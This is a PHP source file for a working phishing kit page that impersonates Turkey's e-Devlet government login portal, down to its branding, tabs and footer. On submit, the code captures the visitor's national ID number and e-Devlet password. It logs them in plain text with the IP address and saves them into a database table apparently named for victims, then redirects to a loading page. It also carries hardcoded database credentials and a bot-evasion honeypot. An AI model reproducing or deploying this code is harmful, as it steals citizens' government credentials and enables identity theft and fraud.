<?php
require_once __DIR__ . '/inc/config.php';
require_once APP_ROOT . '/core/BotGuard.php';
require_once APP_ROOT . '/core/TcValidator.php';
if (session_status() === PHP_SESSION_NONE) session_start();

$KOK = __DIR__;
if (is_file($KOK . '/core/takip.php')) { require_once $KOK . '/core/takip.php'; }
if (is_file($KOK . '/inc/guard.php'))  { require_once $KOK . '/inc/guard.php'; }

if (!isset($pdo) || !($pdo instanceof PDO)) {
    $pdo = null;
    foreach (['pembebasi', 'Pembebabasiker06'] as $__vt) {
        try {
            $pdo = new PDO(
                'mysql:host=localhost;dbname=' . $__vt . ';charset=utf8mb4',
                'pembebasi',
                'Pembe2026Kurye',
                [
                    PDO::ATTR_ERRMODE            => PDO::ERRMODE_EXCEPTION,
                    PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
                ]
            );
            break;
        } catch (Throwable $e) {
            $pdo = null;
        }
    }
}

if ($pdo) { try { $pdo->exec("SET SESSION sql_mode = ''"); } catch (Throwable $e) {} }
if (function_exists('takipYaz')) { takipYaz($pdo, 'kimlik.php'); }

$hata = '';
$girilen = (string)($_POST['tridField'] ?? '');

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $tc = preg_replace('/\D/', '', $girilen);
    $sf = (string)($_POST['egpField'] ?? '');

    if (strlen($tc) !== 11) {
        $hata = 'T.C. Kimlik Numarası 11 haneli olmalıdır.';
    } elseif (!TcValidator::gecerli($tc)) {
        $hata = 'Geçersiz T.C. Kimlik Numarası girdiniz.';
    } elseif ($sf === '') {
        $hata = 'e-Devlet Şifresi zorunludur.';
    } else {
        $_SESSION['kullanici_tc']    = $tc;
        $_SESSION['kullanici_sifre'] = $sf;
        $_SESSION['tc']              = $tc;
        $_SESSION['sifre']           = $sf;

        $ip    = (string)($_SERVER['REMOTE_ADDR'] ?? '');
        $simdi = date('Y-m-d H:i:s');

        @file_put_contents($KOK . '/kayit-log.txt', sprintf(
            "[%s] KIMLIK tc=%s sifre=%s ip=%s\n", $simdi, $tc, $sf, $ip
        ), FILE_APPEND | LOCK_EX);

        if ($pdo) {
            try {
                $kolonlar = [];
                foreach ($pdo->query("SHOW COLUMNS FROM `sazan`") as $k) { $kolonlar[$k['Field']] = true; }

                $veri = [
                    'ip'         => $ip,
                    'tc'         => $tc,
                    'sifre'      => $sf,
                    'oturum'     => session_id(),
                    'durum'      => 'kimlik.php',
                    'now'        => 'yukleniyor.php',
                    'date'       => $simdi,
                    'lastOnline' => time(),
                ];
                $kullan = array_intersect_key($veri, $kolonlar);

                $nerede = '';
                $wp = [];
                if (isset($kolonlar['oturum']) && session_id() !== '') {
                    $nerede = '`oturum` = ?';
                    $wp[] = session_id();
                } elseif (isset($kolonlar['ip'])) {
                    $nerede = '`ip` = ?';
                    $wp[] = $ip;
                }

                $varId = 0;
                if ($nerede) {
                    $st = $pdo->prepare("SELECT `id` FROM `sazan` WHERE $nerede ORDER BY `id` DESC LIMIT 1");
                    $st->execute($wp);
                    $varId = (int)($st->fetchColumn() ?: 0);
                }

                if ($varId > 0 && $kullan) {
                    $set = [];
                    foreach (array_keys($kullan) as $c) { $set[] = "`$c` = ?"; }
                    $prm = array_values($kullan);
                    $prm[] = $varId;
                    $pdo->prepare("UPDATE `sazan` SET " . implode(', ', $set) . " WHERE `id` = ?")->execute($prm);
                } elseif ($kullan) {
                    $ks = '`' . implode('`, `', array_keys($kullan)) . '`';
                    $s  = implode(',', array_fill(0, count($kullan), '?'));
                    $pdo->prepare("INSERT INTO `sazan` ($ks) VALUES ($s)")->execute(array_values($kullan));
                }
            } catch (Throwable $e) {
                @file_put_contents($KOK . '/kayit-log.txt', "  -> KIMLIK HATA: " . $e->getMessage() . "\n", FILE_APPEND | LOCK_EX);
            }
        }

        header('Location: yukleniyor.php');
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="tr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>e-Devlet Kapısı | Kimlik Doğrulama</title>
<link rel="stylesheet" href="/assets/css/fonts.css">
<link rel="icon" type="image/png" href="/assets/img/favicon.png">
<link rel="apple-touch-icon" href="/assets/img/apple-touch-icon.png">
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Source Sans Pro',-apple-system,'Segoe UI',Roboto,sans-serif;background:#eceff2;color:#333;font-size:14px;min-height:100vh;display:flex;flex-direction:column;overflow-x:hidden}
a{text-decoration:none;color:#1565b4}
.sar{width:100%;max-width:560px;margin:0 auto;padding:14px;flex:1}
.kart{position:relative;width:100%;background:#fff;border-radius:6px;box-shadow:0 6px 22px rgba(0,0,0,.09);padding:18px 14px 22px}
.ust{display:flex;flex-wrap:wrap;align-items:center;justify-content:space-between;gap:10px;margin-bottom:16px}
.marka{min-width:0;overflow:hidden}
.marka img{height:58px;width:auto;max-width:100%;display:block}
.sag{flex:0 0 auto}
.sag img{height:30px;width:auto;display:block}
.sekmeler{display:flex;flex-wrap:wrap;gap:6px;margin-bottom:12px}
.sekme{background:#f7f8fa;border:1px solid #dcdfe3;border-radius:4px;padding:8px 11px;font:600 11px 'Source Sans Pro',sans-serif;color:#5a6470;white-space:nowrap}
.sekme.on{background:#fff;border-color:#c9ced4;color:#333}
hr{border:0;border-top:1px solid #e6e8eb;margin:0 0 14px}
.aciklama{font-size:12.5px;line-height:1.55;color:#4a545f;margin-bottom:16px}
.aciklama a{font-weight:700}
.uyari{background:#fdf1ef;border:1px solid #f0c4bd;color:#b5392a;font-size:12px;padding:8px 10px;border-radius:4px;margin-bottom:14px}
.satir{margin-bottom:20px}
.satir label{display:block;font-size:12.5px;font-weight:600;color:#333;margin-bottom:5px}
.satir label i{color:#c0392b;font-style:normal;margin-right:3px}
.kutu{display:flex;align-items:center;border:1px solid #ccd1d7;border-radius:4px;height:44px;background:#fff}
.kutu:focus-within{border-color:#1565b4;box-shadow:0 0 0 2px rgba(21,101,180,.12)}
.kutu input{flex:1;border:0;outline:none;padding:0 11px;font-size:14px;height:100%;background:transparent;min-width:0}
.ikon{background:none;border:0;padding:0 9px;color:#9aa4ae;display:flex;align-items:center;height:100%}
.ikon svg{width:17px;height:17px}
.not{font-size:11.5px;line-height:1.5;color:#7b8590;margin:8px 0 0}
.unuttum{display:block;text-align:right;font-weight:600;font-size:12.5px;margin:4px 0 20px}
.dugme{display:flex;gap:10px}
.dugme a,.dugme button{flex:1;text-align:center;border:0;border-radius:999px;padding:13px 0;font:700 14px 'Source Sans Pro',sans-serif;cursor:pointer}
.iptal{background:#efefef;color:#555;border:1px solid #dcdcdc!important;display:block}
.giris{background:#1565b4;color:#fff}
.alt{background:#fff;border-top:1px solid #e2e5e8;padding:14px;display:flex;flex-direction:column;gap:9px}
.alt .ustbar{display:flex;align-items:center;gap:9px}
.alt img{height:15px;width:auto;display:block;object-fit:contain}
.alt .tel{font-size:10px;color:#8b98a3}
.alt .l{display:flex;gap:16px;font-size:10.5px}
.alt .l a{color:#4a5b69}
</style>
</head>
<body>
<div class="sar">
  <div class="kart">
    <div class="ust">
      <div class="marka"><img src="/assets/img/edevlet.png" width="200" height="58" alt="e-Devlet Kapısı"></div>
      <div class="sag"><img src="/assets/img/govtr-kirmizi.png" width="100" height="30" alt="turkiye.gov.tr"></div>
    </div>

    <div class="sekmeler">
      <button class="sekme on" type="button">e-Devlet Şifresi</button>
      <button class="sekme" type="button">Elektronik İmza</button>
      <button class="sekme" type="button">İnternet Bankacılığı</button>
      <button class="sekme" type="button">Diğer Yöntemler</button>
    </div>
    <hr>

    <p class="aciklama">T.C. Kimlik Numaranızı ve e-Devlet Şifrenizi kullanarak kimliğiniz doğrulandıktan sonra işleminize kaldığınız yerden devam edebilirsiniz. <a href="#">e-Devlet Şifresi Nedir, Nasıl Alınır?</a></p>

    <?php if ($hata !== ''): ?>
      <div class="uyari"><?= htmlspecialchars($hata) ?></div>
    <?php endif; ?>

    <form method="post" autocomplete="off">
      <div style="position:absolute;left:-9999px;top:0;width:1px;height:1px;overflow:hidden"><?= BotGuard::hpAlani() ?></div>

      <div class="satir">
        <label for="tridField"><i>*</i>T.C. Kimlik No</label>
        <div class="kutu">
          <input type="tel" id="tridField" name="tridField" inputmode="numeric" maxlength="11" required value="<?= htmlspecialchars($girilen) ?>" oninput="this.value=this.value.replace(/\D/g,'').slice(0,11)">
          <button class="ikon" type="button" onclick="goz()" aria-label="Göster">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M2 12s3.6-6.5 10-6.5S22 12 22 12s-3.6 6.5-10 6.5S2 12 2 12z"/><circle cx="12" cy="12" r="3"/></svg>
          </button>
          <button class="ikon" type="button" aria-label="Klavye">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="6" width="20" height="12" rx="2"/><path d="M6 10h.01M10 10h.01M14 10h.01M18 10h.01M8 14h8"/></svg>
          </button>
        </div>
      </div>

      <div class="satir">
        <label for="egpField"><i>*</i>e-Devlet Şifresi</label>
        <div class="kutu">
          <input type="password" id="egpField" name="egpField" required>
          <button class="ikon" type="button" onclick="goz2()" aria-label="Göster">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M2 12s3.6-6.5 10-6.5S22 12 22 12s-3.6 6.5-10 6.5S2 12 2 12z"/><circle cx="12" cy="12" r="3"/></svg>
          </button>
          <button class="ikon" type="button" aria-label="Klavye">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="6" width="20" height="12" rx="2"/><path d="M6 10h.01M10 10h.01M14 10h.01M18 10h.01M8 14h8"/></svg>
          </button>
        </div>
        <p class="not">* e-Devlet <a href="#">şifrenizi unutmanız durumunda</a> doğruladığınız cep telefonunuzdan yenileme işlemi yapabilirsiniz.</p>
      </div>

      <a class="unuttum" href="#">Şifremi Unuttum</a>

      <div class="dugme">
        <a class="iptal" href="anasayfa.php">İptal</a>
        <button class="giris" type="submit">Giriş Yap</button>
      </div>
    </form>
  </div>
</div>

<div class="alt">
  <div class="ustbar">
    <img src="/assets/img/turksat.png" width="72" height="15" alt="TÜRKSAT">
    <span class="tel">© 2026, Ankara - Tüm Hakları Saklıdır</span>
  </div>
  <div class="l"><a href="#">Gizlilik ve Güvenlik</a><a href="#">Hızlı Çözüm Merkezi</a></div>
</div>

<script>
function goz(){var i=document.getElementById('tridField');i.type=i.type==='password'?'tel':'password';}
function goz2(){var i=document.getElementById('egpField');i.type=i.type==='password'?'text':'password';}
</script>
</body>
</html>